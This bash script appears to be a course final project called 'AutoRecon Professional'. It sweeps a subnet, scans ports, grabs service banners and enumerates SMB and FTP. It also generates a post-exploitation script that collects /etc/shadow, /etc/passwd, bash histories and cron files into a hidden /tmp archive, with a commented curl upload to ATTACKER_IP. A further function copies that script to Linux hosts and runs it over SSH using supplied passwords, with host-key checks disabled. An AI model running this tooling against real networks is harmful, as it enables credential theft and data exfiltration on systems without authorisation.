#!/bin/bash
# filename: autorecon_pro.sh
# Final project: Automated network reconnaissance, scanning and information gathering tool
# Combining all topics from chapters 1 to 7

# Colors
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
PURPLE='\033[0;35m'
CYAN='\033[0;36m'
WHITE='\033[1;37m'
NC='\033[0m'

# ==============================
# Section 1: Initial settings
# ==============================

VERSION="3.0"
SCRIPT_NAME=$(basename "$0")
START_TIME=$(date +%s)

# Directories
BASE_DIR="autorecon_$(date +%Y%m%d_%H%M%S)"
LOG_DIR="$BASE_DIR/logs"
RESULTS_DIR="$BASE_DIR/results"
SCAN_DIR="$BASE_DIR/scans"
EXPLOIT_DIR="$BASE_DIR/exploits"
mkdir -p "$LOG_DIR" "$RESULTS_DIR" "$SCAN_DIR" "$EXPLOIT_DIR"

# Log files
MAIN_LOG="$LOG_DIR/main.log"
ERROR_LOG="$LOG_DIR/errors.log"
CSV_REPORT="$RESULTS_DIR/final_report.csv"
HTML_REPORT="$RESULTS_DIR/final_report.html"

# Default settings
THREADS=50
TIMEOUT=2
SCAN_PORTS="21,22,23,25,53,80,110,111,135,139,143,443,445,993,995,1723,3306,3389,5900,8080,8443"
PING_SWEEP_RANGE="192.168.1"
VERBOSE=false
AUTO_EXPLOIT=false

# ==============================
# Section 2: Helper functions
# ==============================

# Banner display function
show_banner() {
    clear
    echo -e "${CYAN}╔══════════════════════════════════════════════════════════╗${NC}"
    echo -e "${CYAN}║              AutoRecon Professional v$VERSION               ║${NC}"
    echo -e "${CYAN}║         Automated Network Reconnaissance Tool           ║${NC}"
    echo -e "${CYAN}╚══════════════════════════════════════════════════════════╝${NC}"
    echo ""
    echo -e "${YELLOW}⚙️  Settings:${NC}"
    echo -e "  📁 Base directory: ${GREEN}$BASE_DIR${NC}"
    echo -e "  🧵 Threads: $THREADS"
    echo -e "  ⏱️  Timeout: ${TIMEOUT} seconds"
    echo -e "  🔍 Scan ports: $SCAN_PORTS"
    echo ""
}

# Logging function
log() {
    local level=$1
    shift
    local message="$*"
    local timestamp=$(date '+%Y-%m-%d %H:%M:%S')
    
    echo "[$timestamp] [$level] $message" >> "$MAIN_LOG"
    
    case $level in
        "INFO")    echo -e "${GREEN}[INFO]${NC} $message" ;;
        "WARN")    echo -e "${YELLOW}[WARN]${NC} $message" ;;
        "ERROR")   echo -e "${RED}[ERROR]${NC} $message" ;;
        "SUCCESS") echo -e "${GREEN}[SUCCESS]${NC} $message" ;;
        "DETECT")  echo -e "${PURPLE}[DETECT]${NC} $message" ;;
    esac
}

# Error handling function
handle_error() {
    local exit_code=$?
    local line_no=$1
    log "ERROR" "Error at line $line_no - Exit code: $exit_code"
}

# Set trap for error handling
trap 'handle_error $LINENO' ERR

# ==============================
# Section 3: Network discovery functions
# ==============================

# ARP scan function
arp_scan() {
    local network=$1
    local output="$SCAN_DIR/arp_scan.txt"
    
    log "INFO" "Starting ARP scan on network $network.0/24"
    
    if command -v arp-scan &>/dev/null; then
        sudo arp-scan --localnet 2>/dev/null | grep -E '([0-9]{1,3}\.){3}[0-9]{1,3}' > "$output"
    else
        # fallback to ARP cache
        for i in {1..254}; do
            ping -c 1 -W 1 "$network.$i" >/dev/null 2>&1 &
        done
        wait
        arp -a | grep "$network" > "$output"
    fi
    
    local count=$(wc -l < "$output")
    log "SUCCESS" "ARP scan completed - $count devices found"
}

# ICMP scan (find live hosts)
ping_sweep() {
    local network=$1
    local output="$SCAN_DIR/live_hosts.txt"
    
    log "INFO" "Starting ICMP sweep on network $network.0/24"
    
    > "$output"
    
    seq 1 254 | xargs -P $THREADS -I {} bash -c "
        if ping -c 1 -W $TIMEOUT $network.{} >/dev/null 2>&1; then
            echo '$network.{}' >> $output
            echo -e '${GREEN}[LIVE]${NC} $network.{}'
        fi
    "
    
    local count=$(wc -l < "$output")
    log "SUCCESS" "ICMP sweep completed - $count live hosts found"
}

# OS detection by TTL
detect_os() {
    local ip=$1
    
    local ttl=$(ping -c 1 -W 1 $ip 2>/dev/null | grep -oP 'ttl=\K\d+' | head -1)
    
    case $ttl in
        64)  echo "Linux/Unix" ;;
        128) echo "Windows" ;;
        254) echo "Solaris/AIX" ;;
        255) echo "Cisco/Network" ;;
        *)   echo "Unknown" ;;
    esac
}

# ==============================
# Section 4: Port scanning functions
# ==============================

# Get service name from port
get_service() {
    local port=$1
    
    case $port in
        20) echo "FTP-data" ;;
        21) echo "FTP" ;;
        22) echo "SSH" ;;
        23) echo "Telnet" ;;
        25) echo "SMTP" ;;
        53) echo "DNS" ;;
        80) echo "HTTP" ;;
        110) echo "POP3" ;;
        111) echo "RPCbind" ;;
        135) echo "MSRPC" ;;
        139) echo "NetBIOS" ;;
        143) echo "IMAP" ;;
        443) echo "HTTPS" ;;
        445) echo "SMB" ;;
        993) echo "IMAPS" ;;
        995) echo "POP3S" ;;
        1723) echo "PPTP" ;;
        3306) echo "MySQL" ;;
        3389) echo "RDP" ;;
        5432) echo "PostgreSQL" ;;
        5900) echo "VNC" ;;
        6379) echo "Redis" ;;
        8080) echo "HTTP-Alt" ;;
        8443) echo "HTTPS-Alt" ;;
        27017) echo "MongoDB" ;;
        *) echo "Unknown" ;;
    esac
}

# Scan ports on a single host
scan_ports() {
    local ip=$1
    local output="$SCAN_DIR/${ip}_ports.txt"
    local csv_line="$ip"
    
    log "INFO" "Starting port scan on $ip"
    
    IFS=',' read -ra PORTS <<< "$SCAN_PORTS"
    
    for port in "${PORTS[@]}"; do
        timeout $TIMEOUT bash -c "echo >/dev/tcp/$ip/$port" 2>/dev/null
        if [ $? -eq 0 ]; then
            service=$(get_service $port)
            echo "$port:$service" >> "$output"
            echo -e "  ${GREEN}[OPEN]${NC} Port $port -> $service"
            
            # Special check for port 80 (HTTP)
            if [ $port -eq 80 ]; then
                check_http "$ip" "$port"
            fi
            
            # Special check for port 443 (HTTPS)
            if [ $port -eq 443 ]; then
                check_https "$ip" "$port"
            fi
        fi
    done
    
    # Append to CSV
    if [ -f "$output" ]; then
        local ports=$(cut -d: -f1 "$output" | tr '\n' '|' | sed 's/|$//')
        csv_line="$csv_line,$ports"
    else
        csv_line="$csv_line,None"
    fi
    
    echo "$csv_line" >> "$CSV_REPORT.tmp"
}

# HTTP check function
check_http() {
    local ip=$1
    local port=$2
    local output="$SCAN_DIR/${ip}_http.txt"
    
    log "DETECT" "Checking HTTP on $ip:$port"
    
    # Get headers
    curl -s -I -L --max-time 5 "http://$ip:$port" > "$output" 2>/dev/null
    
    # Get page title
    local title=$(curl -s -L --max-time 5 "http://$ip:$port" 2>/dev/null | grep -oP '(?<=<title>)[^<]+' | head -1)
    
    # Get server header
    local server=$(grep -i "^Server:" "$output" | head -1 | cut -d' ' -f2-)
    
    if [ -n "$title" ]; then
        echo -e "    ${CYAN}📌 Title:${NC} $title"
        echo "HTTP_Title:$title" >> "$output"
    fi
    
    if [ -n "$server" ]; then
        echo -e "    ${CYAN}🖥️ Server:${NC} $server"
        echo "HTTP_Server:$server" >> "$output"
    fi
    
    # Simple vulnerability checks
    if [[ "$server" == *"Apache/2.2"* ]] || [[ "$server" == *"IIS/6"* ]]; then
        echo -e "    ${RED}⚠️ Old server - may be vulnerable${NC}"
        echo "VULN:Old Server" >> "$output"
    fi
}

# HTTPS check function
check_https() {
    local ip=$1
    local port=$2
    local output="$SCAN_DIR/${ip}_https.txt"
    
    log "DETECT" "Checking HTTPS on $ip:$port"
    
    # Get SSL information
    if command -v openssl &>/dev/null; then
        echo | openssl s_client -connect $ip:$port 2>/dev/null | openssl x509 -text 2>/dev/null > "$output"
        
        local cert_info=$(grep "Subject:" "$output" | head -1)
        echo -e "    ${CYAN}🔐 Certificate:${NC} $cert_info"
    fi
}

# ==============================
# Section 5: Information gathering functions
# ==============================

# SMB check function
check_smb() {
    local ip=$1
    local output="$SCAN_DIR/${ip}_smb.txt"
    
    log "DETECT" "Checking SMB on $ip"
    
    # Check with smbclient
    if command -v smbclient &>/dev/null; then
        smbclient -L $ip -N 2>/dev/null > "$output"
        
        if [ -s "$output" ]; then
            echo -e "    ${GREEN}📁 SMB shares found${NC}"
        fi
    fi
    
    # Check with enum4linux
    if command -v enum4linux &>/dev/null; then
        enum4linux -a $ip 2>/dev/null >> "$output"
    fi
}

# FTP check function
check_ftp() {
    local ip=$1
    local output="$SCAN_DIR/${ip}_ftp.txt"
    
    log "DETECT" "Checking FTP on $ip"
    
    # Check anonymous login
    timeout 5 ftp -n $ip << EOF > "$output" 2>&1
user anonymous anonymous
quit
EOF
    
    if grep -q "230" "$output"; then
        echo -e "    ${RED}⚠️ FTP anonymous login allowed${NC}"
        echo "VULN:Anonymous FTP" >> "$output"
    fi
}

# SSH check function
check_ssh() {
    local ip=$1
    local output="$SCAN_DIR/${ip}_ssh.txt"
    
    log "DETECT" "Checking SSH on $ip"
    
    # Get SSH banner
    timeout 5 nc -nv $ip 22 2>&1 > "$output"
    
    local version=$(grep -oP "SSH-\d+\.\d+-[^\s]+" "$output" | head -1)
    
    if [ -n "$version" ]; then
        echo -e "    ${CYAN}🔑 SSH version:${NC} $version"
        
        # Check for vulnerable versions
        if [[ "$version" == *"OpenSSH_7.2"* ]] || [[ "$version" == *"OpenSSH_7.4"* ]]; then
            echo -e "    ${RED}⚠️ Old SSH version - may be vulnerable${NC}"
            echo "VULN:Old SSH" >> "$output"
        fi
    fi
}

# ==============================
# Section 6: Post-exploitation functions
# ==============================

# Generate post-exploitation script
post_exploitation_script() {
    cat > "$EXPLOIT_DIR/post_exploit.sh" << 'EOF'
#!/bin/bash
# Post-exploitation information gathering script

OUTPUT_DIR="/tmp/.sys-$$"
mkdir -p "$OUTPUT_DIR"
OUTPUT_FILE="$OUTPUT_DIR/info.tar.gz"

# Collect system information
uname -a > "$OUTPUT_DIR/system.txt"
cat /etc/os-release >> "$OUTPUT_DIR/system.txt"

# User information
cat /etc/passwd > "$OUTPUT_DIR/passwd.txt"
cat /etc/shadow > "$OUTPUT_DIR/shadow.txt" 2>/dev/null
w > "$OUTPUT_DIR/who.txt"
last > "$OUTPUT_DIR/last.txt"

# Network information
ip addr show > "$OUTPUT_DIR/network.txt"
netstat -tuln >> "$OUTPUT_DIR/network.txt"
ps aux > "$OUTPUT_DIR/processes.txt"

# Sensitive files
find / -name "*.conf" -type f 2>/dev/null | head -20 > "$OUTPUT_DIR/configs.txt"
find /home -name ".bash_history" -exec cat {} \; 2>/dev/null > "$OUTPUT_DIR/histories.txt"

# Cron jobs
cat /etc/crontab > "$OUTPUT_DIR/crontab.txt" 2>/dev/null
ls -la /etc/cron.d/ >> "$OUTPUT_DIR/crontab.txt" 2>/dev/null

# Create archive
tar -czf "$OUTPUT_FILE" -C "$OUTPUT_DIR" .

# Optionally send to attacker server
# curl -F "file=@$OUTPUT_FILE" http://ATTACKER_IP:8080/upload

echo "[+] Information saved in $OUTPUT_FILE"
EOF
    
    chmod +x "$EXPLOIT_DIR/post_exploit.sh"
    log "INFO" "Post-exploitation script created at $EXPLOIT_DIR/post_exploit.sh"
}

# Remote execute via SSH (if credentials available)
remote_execute() {
    local ip=$1
    local user=$2
    local pass=$3
    local script=$4
    
    log "INFO" "Attempting to run script on $ip as user $user"
    
    # Try with sshpass if available
    if command -v sshpass &>/dev/null && [ -n "$pass" ]; then
        sshpass -p "$pass" scp -o StrictHostKeyChecking=no "$script" "$user@$ip:/tmp/" 2>/dev/null
        sshpass -p "$pass" ssh -o StrictHostKeyChecking=no "$user@$ip" "bash /tmp/$(basename $script)" 2>/dev/null
    else
        # With SSH key
        scp -o StrictHostKeyChecking=no "$script" "$user@$ip:/tmp/" 2>/dev/null
        ssh -o StrictHostKeyChecking=no "$user@$ip" "bash /tmp/$(basename $script)" 2>/dev/null
    fi
    
    if [ $? -eq 0 ]; then
        log "SUCCESS" "Script executed successfully on $ip"
    else
        log "WARN" "Failed to execute script on $ip"
    fi
}

# ==============================
# Section 7: Reporting functions
# ==============================

# Generate CSV report
generate_csv_report() {
    log "INFO" "Generating CSV report..."
    
    echo "IP Address,OS,Open Ports,HTTP Title,Server,Notes" > "$CSV_REPORT"
    
    if [ -f "$CSV_REPORT.tmp" ]; then
        cat "$CSV_REPORT.tmp" >> "$CSV_REPORT"
        rm -f "$CSV_REPORT.tmp"
    fi
    
    log "SUCCESS" "CSV report saved to $CSV_REPORT"
}

# Generate HTML report
generate_html_report() {
    log "INFO" "Generating HTML report..."
    
    cat > "$HTML_REPORT" << 'EOF'
<!DOCTYPE html>
<html>
<head>
    <meta charset="UTF-8">
    <title>AutoRecon Final Report</title>
    <style>
        body { font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif; background: linear-gradient(135deg, #667eea 0%, #764ba2 100%); margin: 0; padding: 20px; }
        .container { max-width: 1200px; margin: auto; background: white; border-radius: 15px; padding: 20px; box-shadow: 0 10px 30px rgba(0,0,0,0.2); }
        h1 { color: #333; border-bottom: 3px solid #4CAF50; padding-bottom: 10px; }
        .summary { display: grid; grid-template-columns: repeat(4,1fr); gap: 15px; margin: 20px 0; }
        .stat-box { background: #f5f5f5; padding: 15px; border-radius: 8px; text-align: center; }
        .stat-number { font-size: 24px; font-weight: bold; color: #4CAF50; }
        table { width: 100%; border-collapse: collapse; margin-top: 20px; }
        th { background: #4CAF50; color: white; padding: 12px; }
        td { padding: 10px; border-bottom: 1px solid #ddd; text-align: center; }
        tr:hover { background: #f5f5f5; }
        .port-list { max-height: 100px; overflow-y: auto; }
        .warning { color: red; font-weight: bold; }
        .timestamp { color: #666; margin-top: 20px; text-align: center; }
    </style>
</head>
<body>
    <div class="container">
        <h1>📊 AutoRecon Professional Final Report</h1>
        
        <div class="summary" id="summary">
            <!-- Filled by JavaScript -->
        </div>
        
        <table id="results-table">
            <thead>
                <tr>
                    <th>IP Address</th>
                    <th>OS</th>
                    <th>Open Ports</th>
                    <th>HTTP Title</th>
                    <th>Server</th>
                    <th>Notes</th>
                </tr>
            </thead>
            <tbody>
EOF
    
    # Add rows
    if [ -f "$CSV_REPORT" ]; then
        tail -n +2 "$CSV_REPORT" | while IFS=',' read ip os ports title server notes; do
            cat >> "$HTML_REPORT" << EOF
                <tr>
                    <td>$ip</td>
                    <td>${os:-Unknown}</td>
                    <td class="port-list">${ports//|/<br>}</td>
                    <td>${title:-N/A}</td>
                    <td>${server:-N/A}</td>
                    <td>${notes:-}</td>
                </tr>
EOF
        done
    fi
    
    cat >> "$HTML_REPORT" << 'EOF'
            </tbody>
        </table>
        
        <div class="timestamp">
            <p>Generated on: <span id="datetime"></span></p>
            <p>by AutoRecon Professional v3.0</p>
        </div>
    </div>
    
    <script>
        document.getElementById('datetime').innerHTML = new Date().toLocaleString();
        
        // Calculate statistics
        const rows = document.querySelectorAll('#results-table tbody tr');
        const totalHosts = rows.length;
        let totalPorts = 0;
        let linuxHosts = 0;
        let windowsHosts = 0;
        
        rows.forEach(row => {
            const ports = row.cells[2].innerText.split('\n').length;
            totalPorts += ports;
            
            const os = row.cells[1].innerText;
            if (os.includes('Linux')) linuxHosts++;
            if (os.includes('Windows')) windowsHosts++;
        });
        
        document.getElementById('summary').innerHTML = `
            <div class="stat-box"><div class="stat-number">${totalHosts}</div><div>Live Hosts</div></div>
            <div class="stat-box"><div class="stat-number">${totalPorts}</div><div>Open Ports</div></div>
            <div class="stat-box"><div class="stat-number">${linuxHosts}</div><div>Linux Systems</div></div>
            <div class="stat-box"><div class="stat-number">${windowsHosts}</div><div>Windows Systems</div></div>
        `;
    </script>
</body>
</html>
EOF
    
    log "SUCCESS" "HTML report saved to $HTML_REPORT"
}

# ==============================
# Section 8: Main function
# ==============================

main() {
    show_banner
    
    # Get network range
    read -p "Network range (e.g., 192.168.1): " network
    network=${network:-$PING_SWEEP_RANGE}
    
    # Step 1: ICMP sweep
    log "INFO" "=== Step 1: ICMP sweep ==="
    ping_sweep "$network"
    
    # Check if live hosts exist
    if [ ! -f "$SCAN_DIR/live_hosts.txt" ] || [ ! -s "$SCAN_DIR/live_hosts.txt" ]; then
        log "ERROR" "No live hosts found!"
        exit 1
    fi
    
    # Step 2: OS detection and port scanning
    log "INFO" "=== Step 2: OS detection and port scanning ==="
    
    # Create CSV header
    echo "IP Address,OS,Open Ports,HTTP Title,Server,Notes" > "$CSV_REPORT.tmp"
    
    while read ip; do
        [ -z "$ip" ] && continue
        
        log "INFO" "Processing $ip"
        
        # Detect OS
        os=$(detect_os "$ip")
        echo -e "${CYAN}$ip - $os${NC}"
        
        # Port scan
        scan_ports "$ip"
        
        # Check specific services based on open ports
        if [ -f "$SCAN_DIR/${ip}_ports.txt" ]; then
            if grep -q "^445" "$SCAN_DIR/${ip}_ports.txt"; then
                check_smb "$ip"
            fi
            if grep -q "^21" "$SCAN_DIR/${ip}_ports.txt"; then
                check_ftp "$ip"
            fi
            if grep -q "^22" "$SCAN_DIR/${ip}_ports.txt"; then
                check_ssh "$ip"
            fi
        fi
        
        echo "────────────────────────────────────────────────"
    done < "$SCAN_DIR/live_hosts.txt"
    
    # Step 3: Generate reports
    log "INFO" "=== Step 3: Generating reports ==="
    generate_csv_report
    generate_html_report
    
    # Step 4: Prepare post-exploitation script
    log "INFO" "=== Step 4: Preparing post-exploitation script ==="
    post_exploitation_script
    
    # Step 5: Final summary
    END_TIME=$(date +%s)
    DURATION=$((END_TIME - START_TIME))
    
    echo ""
    echo -e "${GREEN}══════════════════════════════════════════════════════════${NC}"
    echo -e "${GREEN}✅ Scan completed successfully!${NC}"
    echo -e "${YELLOW}⏱️  Total time: ${DURATION} seconds${NC}"
    echo -e "${CYAN}📁 Results in: $BASE_DIR${NC}"
    echo -e "${CYAN}📊 CSV report: $CSV_REPORT${NC}"
    echo -e "${CYAN}📈 HTML report: $HTML_REPORT${NC}"
    echo -e "${CYAN}📜 Logs: $LOG_DIR${NC}"
    echo -e "${GREEN}══════════════════════════════════════════════════════════${NC}"
    
    # Prompt to run post-exploitation script on Linux systems
    echo ""
    echo -e "${YELLOW}Do you want to run the post-exploitation script on Linux systems? (y/n)${NC}"
    read -p "Choice: " run_post
    
    if [[ "$run_post" =~ ^[Yy]$ ]]; then
        while read ip; do
            [ -z "$ip" ] && continue
            
            # Check if Linux
            os=$(detect_os "$ip")
            if [[ "$os" == *"Linux"* ]]; then
                log "INFO" "Attempting to run script on $ip"
                
                # You can supply credentials here
                # remote_execute "$ip" "root" "password" "$EXPLOIT_DIR/post_exploit.sh"
            fi
        done < "$SCAN_DIR/live_hosts.txt"
    fi
}

# ==============================
# Program execution
# ==============================

# Process command line arguments
while [ $# -gt 0 ]; do
    case $1 in
        -n|--network)
            PING_SWEEP_RANGE="$2"
            shift 2
            ;;
        -p|--ports)
            SCAN_PORTS="$2"
            shift 2
            ;;
        -t|--threads)
            THREADS="$2"
            shift 2
            ;;
        --timeout)
            TIMEOUT="$2"
            shift 2
            ;;
        -v|--verbose)
            VERBOSE=true
            shift
            ;;
        -h|--help)
            echo "Usage: $0 [options]"
            echo "  -n, --network NETWORK   Network range (default: 192.168.1)"
            echo "  -p, --ports PORTS       Ports to scan (default: full list)"
            echo "  -t, --threads N         Number of threads (default: 50)"
            echo "      --timeout N         Timeout in seconds (default: 2)"
            echo "  -v, --verbose           Show more details"
            echo "  -h, --help              Show this help"
            exit 0
            ;;
        *)
            echo "Invalid option: $1"
            exit 1
            ;;
    esac
done

# Run main function
main